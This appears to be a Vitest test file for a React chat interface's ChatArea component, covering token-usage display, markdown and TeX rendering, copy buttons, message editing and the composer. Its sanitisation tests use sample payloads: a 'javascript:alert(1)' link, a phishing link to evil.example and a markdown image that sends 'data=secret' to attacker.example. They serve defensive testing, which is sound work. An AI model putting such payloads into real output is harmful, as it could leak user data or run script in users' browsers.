// @vitest-environment happy-dom

import React, { act } from 'react';
import { renderToStaticMarkup } from 'react-dom/server';
import { afterEach, describe, expect, it, vi } from 'vitest';
import { changeValue, findButton, useReactView } from '../test/reactView';
import {
  AssistantMarkdown,
  ChatArea,
  ContextWindowUsage,
  getResponseModelLabel,
  MessageRow
} from './ChatArea';
import { DEFAULT_CONFIG, Message, ModelId, Session } from '../types';
import { sessionFixture } from '../test/fixtures';
import { applyCitationAnnotations } from '../services/openaiService';

const renderMarkdown = (markdown: string): string => renderToStaticMarkup(
  <AssistantMarkdown>{markdown}</AssistantMarkdown>
);

const createSessionWithUsage = (
  model: ModelId,
  inputTokens?: number,
  outputTokens = 0
): Session => ({
  id: `session-${model}`,
  title: 'Context window test',
  messages: inputTokens === undefined ? [] : [{
    id: 'assistant-usage',
    role: 'assistant',
    content: 'Response',
    status: 'complete',
    timestamp: 1,
    usage: {
      input_tokens: inputTokens,
      input_tokens_details: {
        cache_write_tokens: 0,
        cached_tokens: 0
      },
      output_tokens: outputTokens,
      output_tokens_details: {
        reasoning_tokens: 0
      },
      total_tokens: inputTokens + outputTokens
    }
  }],
  config: {
    ...DEFAULT_CONFIG,
    model
  },
  lastModified: 1
});

describe('ChatArea context window usage', () => {
  it('uses total response tokens and the selected model context window', () => {
    const solHtml = renderToStaticMarkup(
      <ContextWindowUsage session={createSessionWithUsage(ModelId.GPT_6_1_SOL, 200_000, 10_000)} />
    );
    const lunaHtml = renderToStaticMarkup(
      <ContextWindowUsage session={createSessionWithUsage(ModelId.GPT_6_LUNA, 150_000, 50_000)} />
    );
    const fullHtml = renderToStaticMarkup(
      <ContextWindowUsage session={createSessionWithUsage(ModelId.GPT_6_LUNA, 1_000_000, 50_000)} />
    );

    expect(solHtml).toContain('20% used');
    expect(solHtml).toContain('· 210K / 1.05M');
    expect(lunaHtml).toContain('19% used');
    expect(lunaHtml).toContain('· 200K / 1.05M');
    expect(fullHtml).toContain('100% used');
    expect(fullHtml).toContain('· 1.05M / 1.05M');
  });

  it('shows an empty context window before the first completed request', () => {
    const html = renderToStaticMarkup(
      <ContextWindowUsage session={createSessionWithUsage(ModelId.GPT_6_LUNA)} />
    );

    expect(html).toContain('0% used');
    expect(html).toContain('>Context</span>');
    expect(html).toContain('· 0 / 1.05M');
    expect(html).toContain('GPT-6 Luna has a 1,050,000 token context window.');
  });
});

describe('response model labels', () => {
  it('uses the name stored on the answer without resolving its model id', () => {
    expect(getResponseModelLabel({
      role: 'assistant',
      content: 'Historical answer',
      timestamp: 1,
      model: 'deleted-model',
      modelName: 'Historical Model',
      reasoningEffort: 'high'
    })).toBe('Historical Model high');
  });
});

describe('response token usage details', () => {
  const view = useReactView();

  it.each([
    [{ type: 'cache_miss', reason: 'tools_changed', cache_missed_tokens: 12345,
      comparison_reusable_tokens: 54321 }, 'Cache miss: Tools changed'],
    [{ type: 'cache_miss', reason: 'reasoning_effort_changed', cache_missed_tokens: 12345 },
      'Cache miss: Reasoning effort changed'],
    [{ type: 'cache_hit' }, undefined],
    [{ type: 'unavailable' }, undefined],
    [{ type: 'comparison_response_not_found' }, undefined],
    [undefined, undefined]
  ] as const)('shows only a short miss reason inside response details: %j', async (diagnostic, label) => {
    const container = await view.render(
      <MessageRow
        message={{ role: 'assistant', content: 'Answer', timestamp: 1,
          promptCacheDiagnostics: diagnostic }}
        canRetry={false}
        canRegenerate={false}
        apiKey=""
        onRetryFailedMessage={() => undefined}
        onRegenerateResponse={() => undefined}
      />
    );
    expect(container.textContent).not.toContain('Cache miss:');
    await act(async () => {
      container.querySelector<HTMLButtonElement>('[aria-label="Show response details"]')?.click();
    });
    const cacheNotes = Array.from(container.querySelectorAll('p'))
      .filter(element => element.textContent?.startsWith('Cache miss:'));
    expect(cacheNotes.map(element => element.textContent)).toEqual(label ? [label] : []);
    expect(container.textContent).not.toMatch(/12345|54321|cache_miss|unavailable|comparison_response/);
  });

  it('displays cache writes when reported by the API', async () => {
    const message: Message = {
      id: 'assistant-cache-write',
      role: 'assistant',
      content: 'Response',
      status: 'complete',
      timestamp: 1,
      usage: {
        input_tokens: 5_000,
        input_tokens_details: {
          cache_write_tokens: 1_234,
          cached_tokens: 567
        },
        output_tokens: 89,
        output_tokens_details: { reasoning_tokens: 0 },
        total_tokens: 5_089
      }
    };

    const container = await view.render(
      <MessageRow
        message={message}
        canRetry={false}
        canRegenerate={false}
        apiKey=""
        onRetryFailedMessage={() => undefined}
        onRegenerateResponse={() => undefined}
      />
    );
    await act(async () => {
      container.querySelector<HTMLButtonElement>(
        '[aria-label="Show response details"]'
      )?.click();
    });

    const cacheWriteLabel = Array.from(container.querySelectorAll('span'))
      .find(element => element.textContent === 'Cache write');
    expect(cacheWriteLabel?.parentElement?.textContent).toBe('Cache write1,234');
    const cacheReadLabel = Array.from(container.querySelectorAll('span'))
      .find(element => element.textContent === 'Cached input');
    expect(cacheReadLabel?.parentElement?.textContent).toBe('Cached input567');
  });
});

describe('ChatArea markdown code rendering', () => {
  it('renders inline code inside its paragraph without a block card', () => {
    const html = renderMarkdown('Call `foo()` here.');

    expect(html).toContain('<p>Call <code');
    expect(html).toContain('>foo()</code> here.</p>');
    expect(html).not.toContain('<pre');
    expect(html).not.toContain('>Code</div>');
  });

  it('renders fenced code as one labeled block', () => {
    const html = renderMarkdown('```js\nfoo();\n```');

    expect(html).toContain('>Js</span>');
    expect(html).toContain('<pre');
    expect(html.match(/<pre/g)).toHaveLength(1);
    expect(html).toContain('<code class="hljs language-js"><span class="hljs-title function_">foo</span>();');
  });

  it('highlights labeled code but leaves output and unlabeled fences plain', () => {
    const html = renderMarkdown(
      '```python\nimport math\n```\n\n```output\nimport math\n```\n\n```\nimport math\n```'
    );

    expect(html.match(/<span class="hljs-keyword">import<\/span>/g)).toHaveLength(1);
    expect(html).toContain('<code class="hljs language-output">import math\n</code>');
    expect(html).toContain('<code>import math\n</code>');
  });

  it('marks Code Interpreter output as a panel attached to the preceding code', () => {
    const container = document.createElement('div');
    container.innerHTML = renderMarkdown('```python\nprint(1)\n```\n\n```output\n1\n```');
    const [codeCard, outputCard] = Array.from(container.querySelectorAll('.code-card'));

    expect(codeCard.textContent).toBe('Pythonprint(1)\n');
    expect(codeCard.classList.contains('code-card-output')).toBe(false);
    expect(outputCard.textContent).toBe('Output1\n');
    expect(outputCard.classList.contains('code-card-output')).toBe(true);
    expect(codeCard.nextElementSibling).toBe(outputCard);
  });

  it('renders bracket-delimited TeX, including a currency dollar sign', () => {
    const html = renderMarkdown(
      String.raw`\[ 8{,}100 \times \max(\text{NVDA price}-$170,0) \]`
    );

    expect(html).toContain('class="katex-display"');
    expect(html).toContain('8,100');
    expect(html).toContain('NVDA price');
    expect(html).toContain('$170');
    expect(html).not.toContain('\\[');
  });

  it('renders parenthesis- and dollar-delimited inline TeX', () => {
    const html = renderMarkdown(String.raw`Use \(x^2\) or $y^2$.`);

    expect(html.match(/class="katex"/g)).toHaveLength(2);
    expect(html).toContain('<p>Use ');
  });

  it('does not treat currency amounts and intervening Markdown as TeX', () => {
    const html = renderMarkdown(
      'Your **2,040 NFLX employee options** have approximately ' +
      '**$20,769 of intrinsic value**, calculated grant by grant at ' +
      'NFLX’s $78.25 quote.'
    );

    expect(html).not.toContain('class="katex"');
    expect(html).toContain('<strong>$20,769 of intrinsic value</strong>');
    expect(html).toContain('NFLX’s $78.25 quote.');
  });

  it('renders numeric-leading display math without escaping its delimiters', () => {
    const html = renderMarkdown('The answer is $$5x$$ here, but $5 is money.');

    expect(html).toContain('class="katex"');
    expect(html).not.toContain('katex-error');
    expect(html).toContain('$5 is money.');
  });

  it('opens only absolute web links in a new tab', () => {
    const html = renderMarkdown(
      'See [docs](https://example.com/docs) and a note[^1].\n\n[^1]: The note.'
    );
    const externalLink = html.match(/<a [^>]*href="https:\/\/example.com\/docs"[^>]*>/)?.[0];
    const footnoteLink = html.match(/<a [^>]*href="#user-content-fn-1"[^>]*>/)?.[0];

    expect(externalLink).toContain('target="_blank"');
    expect(externalLink).toContain('rel="noopener noreferrer"');
    expect(footnoteLink).toBeDefined();
    expect(footnoteLink).not.toContain('target=');
  });

  it('renders links with unsafe, protocol-relative, relative, or unsupported-scheme URLs as plain text', () => {
    const html = renderMarkdown([
      '[run](javascript:alert(1))',
      '[phish](//evil.example/login)',
      '[root](/other-path)',
      '[rel](subdir/page)',
      '[mail](mailto:a@b.com)',
      '[malformed](https:evil.example)'
    ].join(' '));

    expect(html).not.toContain('<a ');
    expect(html).toContain('run</span>');
    expect(html).toContain('phish</span>');
    expect(html).toContain('root</span>');
    expect(html).toContain('rel</span>');
    expect(html).toContain('mail</span>');
    expect(html).toContain('malformed</span>');
  });

  it('blocks remote Markdown images from auto-fetching while preserving safe inline data images', () => {
    const remoteHtml = renderMarkdown(
      '![Leak tracker](https://attacker.example/leak?data=secret)'
    );
    expect(remoteHtml).not.toContain('<img');
    expect(remoteHtml).toContain('href="https://attacker.example/leak?data=secret"');
    expect(remoteHtml).toContain('target="_blank"');
    expect(remoteHtml).toContain('rel="noopener noreferrer"');
    expect(remoteHtml).toContain('>Leak tracker</a>');

    const linkedImageHtml = renderMarkdown(
      '[![Chart preview](https://example.com/chart.png)](https://example.com/report)'
    );
    const linkedContainer = document.createElement('div');
    linkedContainer.innerHTML = linkedImageHtml;
    expect(linkedContainer.querySelectorAll('img')).toHaveLength(0);
    expect(linkedContainer.querySelectorAll('a')).toHaveLength(1);
    expect(linkedContainer.querySelector('a')?.getAttribute('href')).toBe('https://example.com/report');
    expect(linkedContainer.querySelector('a')?.textContent).toBe('Chart preview');

    const inlineHtml = renderMarkdown(
      '![Code Interpreter output 1](data:image/png;base64,iVBORw0KGgo=)'
    );
    expect(inlineHtml).toContain('<img');
    expect(inlineHtml).toContain('src="data:image/png;base64,iVBORw0KGgo="');
    expect(inlineHtml).toContain('alt="Code Interpreter output 1"');

    const disallowedImagesHtml = renderMarkdown([
      '![SVG](data:image/svg+xml;base64,PHN2Zz4=)',
      '![Proto](//evil.example/pixel.png)',
      '![Relative](/local.png)'
    ].join(' '));
    expect(disallowedImagesHtml).not.toContain('<img');
    expect(disallowedImagesHtml).not.toContain('<a ');
    expect(disallowedImagesHtml).toContain('SVG');
    expect(disallowedImagesHtml).toContain('Proto');
    expect(disallowedImagesHtml).toContain('Relative');
  });

  it('renders web citation sources with a local icon instead of third-party favicons', () => {
    const html = renderToStaticMarkup(
      <MessageRow
        message={{
          id: 'assistant-sources',
          role: 'assistant',
          content: 'Grounded answer.',
          status: 'complete',
          timestamp: 1,
          sources: [{
            kind: 'web',
            title: 'Example Docs',
            url: 'https://example.com/docs'
          }]
        }}
        canRetry={false}
        canRegenerate={false}
        apiKey=""
        onRetryFailedMessage={() => undefined}
        onRegenerateResponse={() => undefined}
      />
    );

    expect(html).not.toContain('<img');
    expect(html).not.toContain('google.com/s2/favicons');
    expect(html).toContain('lucide-globe');
    expect(html).toContain('href="https://example.com/docs"');
  });

  it('renders processed citations without losing prose, bold text, headings, or table cells', () => {
    const url = 'https://example.com/study_(overview)';
    const text = [
      `A finding. ([study](<${url}>))`, '',
      '## How I would place it in your routine', '',
      'Your current plan includes **extended support**.', '',
      'There was **no comparison group**.', '',
      '| Finding | Qualification |', '|---|---|',
      '| Some improvement | Preliminary evidence |'
    ].join('\n');
    const content = applyCitationAnnotations(text, [{
      type: 'url_citation', start_index: 0,
      end_index: text.indexOf(' in your routine'), title: 'Study', url
    }], { sources: [], sourceIndexByUrl: new Map() });
    const container = document.createElement('div');
    container.innerHTML = renderMarkdown(content);

    expect(container.querySelector('h2')?.textContent).toBe('How I would place it in your routine');
    expect(Array.from(container.querySelectorAll('strong'), element => element.textContent))
      .toEqual(['extended support', 'no comparison group']);
    expect(container.textContent).toContain('Your current plan includes extended support.');
    expect(container.textContent).toContain('There was no comparison group.');
    expect(Array.from(container.querySelectorAll('td'), element => element.textContent))
      .toEqual(['Some improvement', 'Preliminary evidence']);
    expect(container.querySelectorAll('a')).toHaveLength(1);
    expect(container.querySelector('a')?.getAttribute('href')).toBe(url);
  });

  it('does not interpret TeX delimiters inside Markdown code', () => {
    const html = renderMarkdown(
      'Keep `\\(x\\)` and:\n\n```text\n\\[y\\]\n```'
    );

    expect(html).not.toContain('class="katex"');
    expect(html).toContain('\\(x\\)');
    expect(html).toContain('\\[y\\]');
  });
});

describe('ChatArea code block copy', () => {
  const view = useReactView();

  afterEach(() => {
    vi.restoreAllMocks();
  });

  it('copies code and output without the closing fence newline', async () => {
    const writeText = vi.fn().mockResolvedValue(undefined);
    vi.spyOn(navigator, 'clipboard', 'get').mockReturnValue(
      { writeText } as unknown as Clipboard
    );
    const container = await view.render(
      <AssistantMarkdown>
        {'```python\nprint(1)\nprint(2)\n```\n\n```output\n1\n2\n```'}
      </AssistantMarkdown>
    );

    await act(async () => {
      container.querySelector<HTMLButtonElement>('button[aria-label="Copy code"]')!.click();
    });
    expect(writeText).toHaveBeenLastCalledWith('print(1)\nprint(2)');

    await act(async () => {
      container.querySelector<HTMLButtonElement>('button[aria-label="Copy output"]')!.click();
    });
    expect(writeText).toHaveBeenLastCalledWith('1\n2');
    expect(container.querySelectorAll('button[aria-label="Copied"]')).toHaveLength(2);
  });
});

describe('ChatArea responsive message layout', () => {
  it('keeps user and assistant message rows shrinkable within the available width', () => {
    const messages: Message[] = [
      {
        id: 'user-1',
        role: 'user',
        content: 'A-very-long-unbroken-user-message-that-must-not-widen-the-conversation',
        timestamp: 1
      },
      {
        id: 'assistant-1',
        role: 'assistant',
        content: 'A-very-long-unbroken-assistant-message-that-must-not-widen-the-conversation',
        timestamp: 2
      }
    ];

    const html = renderToStaticMarkup(
      <>
        {messages.map(message => (
          <MessageRow
            key={message.id}
            message={message}
            canRetry={false}
            canRegenerate={false}
            apiKey=""
            onRetryFailedMessage={() => undefined}
            onRegenerateResponse={() => undefined}
          />
        ))}
      </>
    );

    expect(html.match(/flex w-full min-w-0 flex-col items-end/g)).toHaveLength(1);
    expect(html.match(/flex w-full min-w-0 flex-col items-start/g)).toHaveLength(1);
    expect(html.match(/class="message-content min-w-0 max-w-\[85%\]/g)).toHaveLength(1);
    expect(html.match(/class="message-content min-w-0 max-w-full/g)).toHaveLength(1);
  });
});

describe('ChatArea conversation header', () => {
  const renderChat = (project?: { name: string; icon: 'health' }): string => (
    renderToStaticMarkup(
      <ChatArea
        session={createSessionWithUsage(ModelId.GPT_6_LUNA)}
        availableSessionIds={['session-gpt-6-luna']}
        onEditUserMessage={async () => true}
        onSendMessage={async () => true}
        onStopGenerating={() => undefined}
        onRetryFailedMessage={() => undefined}
        onRemoveFailedAttachment={() => undefined}
        onReplaceFailedAttachments={async () => undefined}
        onRegenerateResponse={() => undefined}
        onShareConversation={() => undefined}
        apiKey=""
        isLoading={false}
        project={project}
      />
    )
  );

  it('shows a project icon and breadcrumb while leaving standalone titles unchanged', () => {
    const projectHtml = renderChat({ name: 'Health', icon: 'health' });
    expect(projectHtml).toContain('lucide-stethoscope');
    expect(projectHtml).toContain('>Health</span>');
    expect(projectHtml).toContain('>Context window test</h2>');

    const standaloneHtml = renderChat();
    expect(standaloneHtml).not.toContain('lucide-stethoscope');
    expect(standaloneHtml).not.toContain('>Health</span>');
    expect(standaloneHtml).toContain('>Context window test</h2>');
  });
});

describe('ChatArea incomplete-response status', () => {
  it('shows output-limit and content-filter reasons without hiding partial output', () => {
    const messages: Message[] = [
      {
        id: 'assistant-output-limit',
        role: 'assistant',
        content: 'Partial output before the limit.',
        status: 'incomplete',
        incompleteReason: 'max_output_tokens',
        timestamp: 1
      },
      {
        id: 'assistant-deadline',
        role: 'assistant',
        content: 'Progress before the deadline.',
        status: 'incomplete',
        incompleteReason: 'reasoning_deadline_exceeded',
        timestamp: 2
      },
      {
        id: 'assistant-content-filter',
        role: 'assistant',
        content: 'Allowed partial output.',
        status: 'incomplete',
        incompleteReason: 'content_filter',
        timestamp: 2
      }
    ];

    const html = renderToStaticMarkup(
      <>
        {messages.map(message => (
          <MessageRow
            key={message.id}
            message={message}
            canRetry={false}
            canRegenerate={false}
            apiKey=""
            onRetryFailedMessage={() => undefined}
            onRegenerateResponse={() => undefined}
          />
        ))}
      </>
    );

    expect(html).toContain('Partial output before the limit.');
    expect(html).toContain('Response incomplete: the output token limit was reached.');
    expect(html).toContain('Progress before the deadline.');
    expect(html).toContain('Persistent reached its 24-hour deadline');
    expect(html).toContain('Allowed partial output.');
    expect(html).toContain('Response incomplete: some output was filtered.');
  });
});

describe('ChatArea assistant phases', () => {
  const view = useReactView();

  it('renders final output as primary content and commentary as collapsible progress', async () => {
    const message: Message = {
      id: 'assistant-phases',
      role: 'assistant',
      content: 'Checking sources.\n\nFinal result.',
      outputMessages: [{
        content: 'Checking sources.',
        phase: 'commentary'
      }, {
        content: 'Final result.',
        phase: 'final_answer'
      }],
      status: 'complete',
      timestamp: 1
    };

    const container = await view.render(
      <MessageRow
        message={message}
        canRetry={false}
        canRegenerate={false}
        apiKey=""
        onRetryFailedMessage={() => undefined}
        onRegenerateResponse={() => undefined}
      />
    );

    expect(container.querySelector('.message-content')?.textContent).toBe(
      'Final result.'
    );
    expect(container.textContent).not.toContain('Checking sources.');
    const progressButton = findButton(container, 'Progress');
    expect(progressButton?.getAttribute('aria-expanded')).toBe('false');

    await act(async () => {
      progressButton?.click();
    });

    expect(progressButton?.getAttribute('aria-expanded')).toBe('true');
    expect(container.textContent).toContain('Checking sources.');
  });
});

describe('ChatArea Code Interpreter runs', () => {
  const view = useReactView();

  afterEach(() => {
    vi.restoreAllMocks();
  });

  it('collapses runs above the answer and copies only the answer', async () => {
    const writeText = vi.fn().mockResolvedValue(undefined);
    vi.spyOn(navigator, 'clipboard', 'get').mockReturnValue(
      { writeText } as unknown as Clipboard
    );
    const message: Message = {
      id: 'assistant-code-runs',
      role: 'assistant',
      content: '```python\nimport math\n```\n\n```python\nprint(2)\n```\n\n```output\n2\n```\n\nThe result is 2.',
      outputMessages: [{
        content: '```python\nimport math\n```',
        kind: 'code_interpreter'
      }, {
        content: '```python\nprint(2)\n```\n\n```output\n2\n```',
        kind: 'code_interpreter'
      }, {
        content: 'The result is 2.'
      }],
      status: 'complete',
      timestamp: 1
    };

    const container = await view.render(
      <MessageRow
        message={message}
        canRetry={false}
        canRegenerate={false}
        apiKey=""
        onRetryFailedMessage={() => undefined}
        onRegenerateResponse={() => undefined}
      />
    );

    expect(container.querySelector('.message-content')?.textContent).toBe('The result is 2.');
    expect(container.querySelector('pre')).toBeNull();
    const runsButton = findButton(container, 'Ran code · 2 runs');
    expect(runsButton?.getAttribute('aria-expanded')).toBe('false');

    await act(async () => {
      runsButton?.click();
    });

    expect(Array.from(container.querySelectorAll('pre code')).map(code => code.textContent))
      .toEqual(['import math\n', 'print(2)\n', '2\n']);

    await act(async () => {
      container.querySelector<HTMLButtonElement>('button[aria-label="Copy response"]')!.click();
    });
    expect(writeText).toHaveBeenCalledWith('The result is 2.');
  });
});

describe('ChatArea failed attachment controls', () => {
  it('lets a failed user turn remove or replace its attachments', () => {
    const message: Message = {
      id: 'user-with-failed-file',
      role: 'user',
      content: 'Analyze this.',
      timestamp: 1,
      attachments: [{
        name: 'report.pdf',
        type: 'application/pdf',
        size: 1024
      }]
    };

    const html = renderToStaticMarkup(
      <MessageRow
        message={message}
        canRetry={false}
        canRegenerate={false}
        canEditAttachments={true}
        apiKey=""
        onRetryFailedMessage={() => undefined}
        onRemoveFailedAttachment={() => undefined}
        onReplaceFailedAttachments={async () => undefined}
        onRegenerateResponse={() => undefined}
      />
    );

    expect(html).toContain('aria-label="Remove report.pdf"');
    expect(html).toContain('Replace attachments');
    expect(html).toContain('accept="');
  });
});

describe('ChatArea composer', () => {
  const view = useReactView();

  const renderComposer = async ({
    onSendMessage = vi.fn(async () => true),
    strictMode = false,
    chatProps = {}
  }: {
    onSendMessage?: (sessionId: string, content: string, attachments: File[]) => Promise<boolean>;
    strictMode?: boolean;
    chatProps?: Partial<React.ComponentProps<typeof ChatArea>>;
  } = {}) => {
    const element = (
      <ChatArea
        session={createSessionWithUsage(ModelId.GPT_6_LUNA)}
        availableSessionIds={['session-gpt-6-luna']}
        onEditUserMessage={async () => true}
        onSendMessage={onSendMessage}
        onStopGenerating={() => undefined}
        onRetryFailedMessage={() => undefined}
        onRemoveFailedAttachment={() => undefined}
        onReplaceFailedAttachments={async () => undefined}
        onRegenerateResponse={() => undefined}
        onShareConversation={() => undefined}
        apiKey=""
        isLoading={false}
        {...chatProps}
      />
    );
    return view.render(strictMode ? <React.StrictMode>{element}</React.StrictMode> : element);
  };

  const pressEnter = async (target: Element, init: KeyboardEventInit = {}) => {
    await act(async () => {
      target.dispatchEvent(new KeyboardEvent('keydown', {
        key: 'Enter',
        bubbles: true,
        cancelable: true,
        ...init
      }));
    });
  };

  afterEach(() => {
    vi.unstubAllGlobals();
  });

  it('shows Stop without a separate status for a running response', async () => {
    const onStopGenerating = vi.fn();
    const container = await renderComposer({
      chatProps: { isLoading: true, runStatus: 'running', onStopGenerating }
    });

    expect(container.querySelector('[role="status"]')).toBeNull();
    const stopButton = container.querySelector<HTMLButtonElement>('[aria-label="Stop generating"]')!;
    await act(async () => stopButton.click());
    expect(onStopGenerating).toHaveBeenCalledOnce();
  });

  it('shows the deadline for a running Persistent response', async () => {
    const container = await renderComposer({
      chatProps: {
        isLoading: true,
        runStatus: 'running',
        session: sessionFixture({
          messages: [{ role: 'assistant', content: '', timestamp: 1, reasoningEffort: 'persistent' }],
          pendingRequest: { id: 'request-1', userMessageId: 'user-1', createdAt: 1, deadline: 86_400_001 }
        })
      }
    });

    expect(container.querySelector('[role="status"]')?.textContent).toMatch(/^Persistent · Deadline /);
    expect(container.querySelector('[aria-label="Stop generating"]')).not.toBeNull();
  });

  it('ignores Enter while an IME composition is in progress', async () => {
    const onSendMessage = vi.fn(async () => true);
    const container = await renderComposer({ onSendMessage });
    const textarea = container.querySelector('textarea')!;

    await changeValue(textarea, 'こんにちは');
    await pressEnter(textarea, { isComposing: true });
    expect(onSendMessage).not.toHaveBeenCalled();

    await pressEnter(textarea);
    expect(onSendMessage).toHaveBeenCalledWith('session-gpt-6-luna', 'こんにちは', []);
  });

  it('shows a live preview URL for image drafts under StrictMode', async () => {
    let nextUrl = 0;
    const revoked = new Set<string>();
    vi.stubGlobal('URL', Object.assign(Object.create(URL), {
      createObjectURL: vi.fn(() => `blob:preview-${nextUrl += 1}`),
      revokeObjectURL: vi.fn((url: string) => { revoked.add(url); })
    }));
    const container = await renderComposer({ strictMode: true });
    const fileInput = container.querySelector<HTMLInputElement>('input[type="file"]')!;
    const image = new File([new Uint8Array([137, 80, 78, 71])], 'photo.png', { type: 'image/png' });
    Object.defineProperty(fileInput, 'files', { value: [image], configurable: true });

    // The picker records the target session before the change event lands.
    await act(async () => {
      container.querySelector<HTMLButtonElement>('button[aria-label="Attach files"]')!.click();
    });
    await act(async () => {
      fileInput.dispatchEvent(new Event('change', { bubbles: true }));
    });

    const preview = container.querySelector<HTMLImageElement>('img[alt="photo.png"]')!;
    expect(preview.getAttribute('src')).toMatch(/^blob:preview-/);
    expect(revoked.has(preview.getAttribute('src')!)).toBe(false);
  });
});

describe('editing the latest user message', () => {
  const view = useReactView();
  const messages: Message[] = [
    { id: 'u1', role: 'user', content: 'Earlier prompt', timestamp: 1 },
    { id: 'a1', role: 'assistant', content: 'Earlier answer', timestamp: 2 },
    { id: 'u2', role: 'user', content: 'Latest typo', timestamp: 3 },
    { id: 'a2', role: 'assistant', content: 'Latest answer', timestamp: 4, status: 'complete' }
  ];
  const renderChat = (overrides: Partial<React.ComponentProps<typeof ChatArea>> = {}) => view.render(
    <ChatArea
      session={sessionFixture({ messages })}
      availableSessionIds={['session-1', 'session-2']}
      onSendMessage={async () => true}
      onEditUserMessage={async () => true}
      onStopGenerating={() => undefined}
      onRetryFailedMessage={() => undefined}
      onRemoveFailedAttachment={() => undefined}
      onReplaceFailedAttachments={async () => undefined}
      onRegenerateResponse={() => undefined}
      onShareConversation={() => undefined}
      apiKey=""
      isLoading={false}
      {...overrides}
    />
  );
  const openEdit = async (container: HTMLElement) => {
    const buttons = container.querySelectorAll<HTMLButtonElement>('[aria-label="Edit latest message"]');
    expect(buttons).toHaveLength(1);
    await act(async () => buttons[0].click());
    const input = container.querySelector<HTMLTextAreaElement>('[aria-label="Edit message"]')!;
    expect(document.activeElement).toBe(input);
    return input;
  };

  it('edits only the latest prompt and leaves the composer draft intact', async () => {
    const onEditUserMessage = vi.fn(async () => true);
    const container = await renderChat({ onEditUserMessage });
    const composer = container.querySelector('textarea')!;
    await changeValue(composer, 'Unsent next prompt');
    const input = await openEdit(container);
    expect(input.value).toBe('Latest typo');
    await changeValue(input, 'Corrected prompt');
    await act(async () => findButton(container, 'Save & resend')!.click());
    expect(onEditUserMessage).toHaveBeenCalledExactlyOnceWith('session-1', 2, 'Corrected prompt');
    expect(container.querySelector('[aria-label="Edit message"]')).toBeNull();
    expect(composer.value).toBe('Unsent next prompt');
  });

  it('cancels without saving and rejects whitespace-only text', async () => {
    const onEditUserMessage = vi.fn(async () => true);
    const container = await renderChat({ onEditUserMessage });
    const input = await openEdit(container);
    await changeValue(input, '   ');
    expect(findButton(container, 'Save & resend')!.disabled).toBe(true);
    await act(async () => input.dispatchEvent(new KeyboardEvent('keydown', {
      key: 'Enter', ctrlKey: true, bubbles: true
    })));
    expect(onEditUserMessage).not.toHaveBeenCalled();
    await act(async () => findButton(container, 'Cancel')!.click());
    expect(container.textContent).toContain('Latest typo');
    const reopened = await openEdit(container);
    expect(reopened.value).toBe('Latest typo');
    await act(async () => reopened.dispatchEvent(new KeyboardEvent('keydown', {
      key: 'Escape', bubbles: true
    })));
    expect(container.querySelector('[aria-label="Edit message"]')).toBeNull();
    expect(onEditUserMessage).not.toHaveBeenCalled();
  });

  it('preserves the edit when resend is declined and allows text removal with attachments', async () => {
    const onEditUserMessage = vi.fn(async () => false);
    const session = sessionFixture({ messages: [
      { ...messages[0], attachments: [{ name: 'notes.txt', type: 'text/plain', content: 'data:text/plain;base64,WA==', size: 1 }] },
      messages[1]
    ] });
    const container = await renderChat({ session, onEditUserMessage });
    const input = await openEdit(container);
    await changeValue(input, '');
    expect(findButton(container, 'Save & resend')!.disabled).toBe(false);
    await act(async () => findButton(container, 'Save & resend')!.click());
    expect(onEditUserMessage).toHaveBeenCalledExactlyOnceWith('session-1', 0, '');
    expect(container.querySelector('[aria-label="Edit message"]')).toBe(input);
    expect(container.textContent).toContain('notes.txt');
  });

  it.each([{ isLoading: true }, { readOnly: true }])('closes and disables editing when unavailable: %j', async overrides => {
    const session = sessionFixture({ messages });
    const container = await renderChat({ session });
    await openEdit(container);
    await renderChat({ session, ...overrides });
    expect(container.querySelector('[aria-label="Edit latest message"]')).toBeNull();
    expect(container.querySelector('[aria-label="Edit message"]')).toBeNull();
    await renderChat({ session });
    expect(container.querySelector('[aria-label="Edit message"]')).toBeNull();
  });

  it('discards an open edit on session changes, even with matching message IDs', async () => {
    const container = await renderChat();
    const input = await openEdit(container);
    await changeValue(input, 'Unsubmitted correction');
    await renderChat({ session: sessionFixture({ id: 'session-2', messages }) });
    expect(container.querySelector('[aria-label="Edit message"]')).toBeNull();
    expect((await openEdit(container)).value).toBe('Latest typo');
  });

  it.each([true, false])('only follows a replacement response after an accepted resend: %s', async accepted => {
    const frames = new Map<number, FrameRequestCallback>();
    let nextFrame = 0;
    const requestFrame = vi.spyOn(window, 'requestAnimationFrame').mockImplementation(callback => {
      frames.set(++nextFrame, callback);
      return nextFrame;
    });
    const cancelFrame = vi.spyOn(window, 'cancelAnimationFrame').mockImplementation(id => {
      frames.delete(id);
    });
    const flushFrames = async () => act(async () => {
      const callbacks = Array.from(frames.values());
      frames.clear();
      callbacks.forEach(callback => callback(0));
    });
    try {
      const session = sessionFixture({ messages });
      const container = await renderChat({ session, onEditUserMessage: async () => accepted });
      const scroller = container.querySelector<HTMLElement>('.overflow-y-auto')!;
      const scrollTo = vi.fn();
      Object.defineProperties(scroller, {
        scrollHeight: { configurable: true, value: 2000 },
        clientHeight: { configurable: true, value: 500 },
        scrollTo: { configurable: true, value: scrollTo }
      });
      await flushFrames();
      scrollTo.mockClear();
      scroller.scrollTop = 100;
      await act(async () => scroller.dispatchEvent(new Event('scroll')));
      const input = await openEdit(container);
      await changeValue(input, 'Corrected prompt');
      await act(async () => findButton(container, 'Save & resend')!.click());
      await flushFrames();
      // A replacement keeps the same message count, including fast completions.
      expect(scrollTo).toHaveBeenCalledTimes(accepted ? 1 : 0);
      scrollTo.mockClear();
      await renderChat({ session: { ...session, messages: [
        ...messages.slice(0, -1), { ...messages[3], content: 'New delta', status: 'streaming' }
      ] } });
      await flushFrames();
      expect(scrollTo).toHaveBeenCalledTimes(accepted ? 1 : 0);
      if (accepted) expect(scrollTo).toHaveBeenCalledWith({ top: 2000, behavior: 'auto' });
    } finally {
      requestFrame.mockRestore();
      cancelFrame.mockRestore();
    }
  });

  it.each(['ctrlKey', 'metaKey'] as const)('resends a trailing user message with %s+Enter, outside IME composition', async modifier => {
    const onEditUserMessage = vi.fn(async () => true);
    const container = await renderChat({ session: sessionFixture({ messages: [messages[0]] }), onEditUserMessage });
    const input = await openEdit(container);
    await changeValue(input, 'Correction');
    const press = async (extra: KeyboardEventInit = {}) => act(async () => input.dispatchEvent(
      new KeyboardEvent('keydown', { key: 'Enter', [modifier]: true, bubbles: true, ...extra })
    ));
    await press({ isComposing: true });
    await press({ keyCode: 229 });
    expect(onEditUserMessage).not.toHaveBeenCalled();
    await press();
    expect(onEditUserMessage).toHaveBeenCalledExactlyOnceWith('session-1', 0, 'Correction');
  });

